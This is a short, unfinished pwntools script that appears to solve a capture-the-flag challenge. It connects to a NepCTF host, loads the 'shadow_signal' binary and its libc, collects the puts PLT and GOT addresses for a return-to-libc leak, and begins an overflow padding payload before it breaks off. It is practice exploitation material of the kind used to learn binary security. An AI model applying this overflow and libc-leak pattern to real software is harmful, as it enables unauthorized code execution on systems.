from pwn import *
from LibcSearcher import *

context(os = 'linux', log_level = 'debug')

p = remote('bwf1dlrv-bbmw-purc-dngq-6a5a20e532620-neptunus.nepctf.com', '443')
elf = ELF('./shadow_signal')
libc = ELF('./libc.so.6')

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']

payload1 = flat(b'a' * (0x8 + 0x8), )